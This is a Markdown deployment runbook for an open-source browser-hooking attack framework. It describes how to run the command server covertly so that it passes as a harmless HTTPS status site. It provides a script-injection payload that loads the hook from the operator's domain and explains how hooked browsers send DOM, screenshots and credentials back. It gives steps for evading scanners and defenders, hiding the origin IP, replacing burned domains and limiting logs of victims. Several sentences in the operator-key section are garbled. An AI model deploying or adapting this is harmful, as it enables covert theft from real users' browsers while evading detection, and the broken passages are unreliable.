# Covert deployment — public but hidden

The goal: the instance is **publicly reachable** (any victim browser can call
home) but to a scanner or a defender it reads as **an ordinary small HTTPS
website** — TLS on 443, a neutral root page, no lab, no framework name
anywhere.

What makes WRAITH "hidden" is the instance, not the code: the repo is
open-source Apache-2.0, so camouflage is about **domain, port, TLS, and the
routes that are up**, not secrecy of the payload.

## What a hooked victim's browser does (the wire signal)

1. `GET https://<domain>/hook.js` — one small script fetch.
2. `GET https://<domain>/beacon?id=…&o=…` — one-shot image beacon the instant
   the payload fires (proof-of-fire that survives WS-blocked networks; it lands
   in the access log like any other page view).
3. One long-lived `wss://<domain>/ws/hook` WebSocket (15s ping/pong cadence,
   otherwise quiet; data flows only when you deploy something).

That is exactly the traffic shape of any modern web app's own WebSocket —
nothing to hide in the pattern, so we hide the **host**.

## Signals to remove (and how)

| Signal | Fix |
|---|---|
| Root `/` says "WRAITH browser hook framework" and links everything | `WRAITH_COVERT=1` → root serves a neutral "All systems operational" page |
| `/lab` — deliberately vulnerable app, XSS scanners light it up | not mounted when `WRAITH_COVERT=1` |
| `/demo` — "Employee Portal" demo victim | not mounted when `WRAITH_COVERT=1` |
| Plain HTTP (password + loot in cleartext; hook blocked on HTTPS pages by mixed content) | nginx + Let's Encrypt, WRAITH on `127.0.0.1` only |
| Port 8090 open (high ports on VPS IPs scream "service") | only 443 public (`WRAITH_BIND_ADDR=127.0.0.1` in Docker) |
| `X-Forwarded-For` spoofable (victim IP field) | nginx pins it to `$remote_addr` |
| Victim's hook fetches html2canvas from cdnjs (extra off-origin hop) | self-host once: drop `html2canvas.min.js` in `public/vendor/` (see `public/vendor/README.md`) |

`/hook.js`, `/ws/hook`, `/login`, `/operator/`, `/vendor/` stay where they are —
they are the tool's working surface, and a monitoring-style domain with a
`/ws/hook` socket is unremarkable.

## Runbook (Docker path)

Prereqs: a small VPS with Docker Compose, and **a domain you control that
plausibly runs WebSockets** — a status/monitoring/relay name. Register it to
the operation, not to the brand; point its A record at the VPS.

1. **Install** (VPS):
   ```bash
   git clone https://github.com/Arcanum-Sec/wraith && cd wraith
   ./setup.sh        # sets operator user/password + WRAITH_SECRET, builds
   ```
2. **Covert config** — add to `.env`:
   ```bash
   WRAITH_COVERT=1
   WRAITH_BIND_ADDR=127.0.0.1
   WRAITH_PUBLIC_URL=https://YOUR_DOMAIN
   ```
   `WRAITH_SESSION_HOURS=2` is a reasonable short operator-session for ops work.
   Then `docker compose up -d --build`.
3. **TLS front**: install `deploy/nginx-wraith.conf` (replace the domain),
   `certbot --nginx -d YOUR_DOMAIN`, `ufw allow 443/tcp 80/tcp` (80 is ACME +
   redirect only).
4. **Self-host the screenshot lib** so the victim never touches a CDN:
   ```bash
   curl -fsSL -o public/vendor/html2canvas.min.js \
     https://cdnjs.cloudflare.com/ajax/libs/html2canvas/1.4.1/html2canvas.min.js
   ```
   (one-time; the capture module tries `/vendor/` first)
5. **Verify**:
   ```bash
   curl -s  https://YOUR_DOMAIN/          # neutral status page, not WRAITH
   curl -sI https://YOUR_DOMAIN/hook.js   # 200, application/javascript
   curl -sI https://YOUR_DOMAIN/lab       # 404
   curl -sI https://YOUR_DOMAIN/demo/     # 404
   curl -sI https://YOUR_DOMAIN/operator/ # 302 -> /login
   ```
   Then open `https://YOUR_DOMAIN/operator/`, log in, and watch a hooked demo
   browser (e.g. from a phone on a different network) appear.

Your payload: `"><script src="https://YOUR_DOMAIN/hook.js"></script>`

## Per-operation checklist

- Fresh `WRAITH_OP_PASSWORD` + `WRAITH_SECRET` per op; `data/` starts empty.
- Note the op window; `data/sessions.json` (plaintext: DOM, screenshots,
  credentials) lives on the VPS — treat the box as the trust boundary
  (`chmod 600`, firewall on, SSH keys only).
- **Scripted operators**: the preferred channel is the
  `Sec-WebSocket-Protocol` header — `wscat -c wss://<domain>/ws/operator
  -H "Sec-WebSocket-Protocol: wraith-key, <urlencoded-password>"` (Node `ws`:
  `new WebSocket(url, ['wraith-key', encodeURIComponent(password)])`) — because
  in the nginx access log. URL-encode the key so any password is a single
  valid subprotocol token (RFC 6455 subprotocols can't hold spaces/commas).
  The legacy `/ws/operator?key=<password>` query channel still works, but it
  puts the operator password in the request line,
  vault, not just a victim map. If you must use `?key=`, keep short log
  retention or strip query strings from `log_format`.
- Access logs record every `GET /hook.js` and WS upgrade — if the host is ever
  captured, the logs are a victim map. Short retention (logrotate daily +
  compress) is enough for classroom-scale ops.
- Burned domain or VPS: re-register a domain, point it at the box (or move the
  box) — the payload is a single URL, so re-minting per op is trivial.

## Teardown

```bash
docker compose down          # keeps ./data — wipe it when you're done with the op
sudo systemctl disable --now nginx   # or leave the front up with a different site
```

## Escalation (only if needed)

- **Hide the origin IP too**: put the domain behind Cloudflare (WSS works);
  nginx then only needs to trust Cloudflare ranges. Costs a `cf-ray` header.
- **Second host**: move WRAITH to a different VPS than your other tooling and
  point only this domain at it.
- **Path camouflage of the console**: if `/operator/` + `/login` must not be
  guessable, add a second nginx `location = /some-token/` rewrite in front —
  the WRAITH paths themselves stay intact (the console hardcodes `/logout`).

## Bare metal

Same runbook without Docker: `bash deploy/deploy.sh` (see
[DEPLOY.md](DEPLOY.md)), then edit `/opt/wraith/wraith.env` to add
`WRAITH_COVERT=1` (host stays `127.0.0.1`), `systemctl restart wraith`, and
install the nginx front.
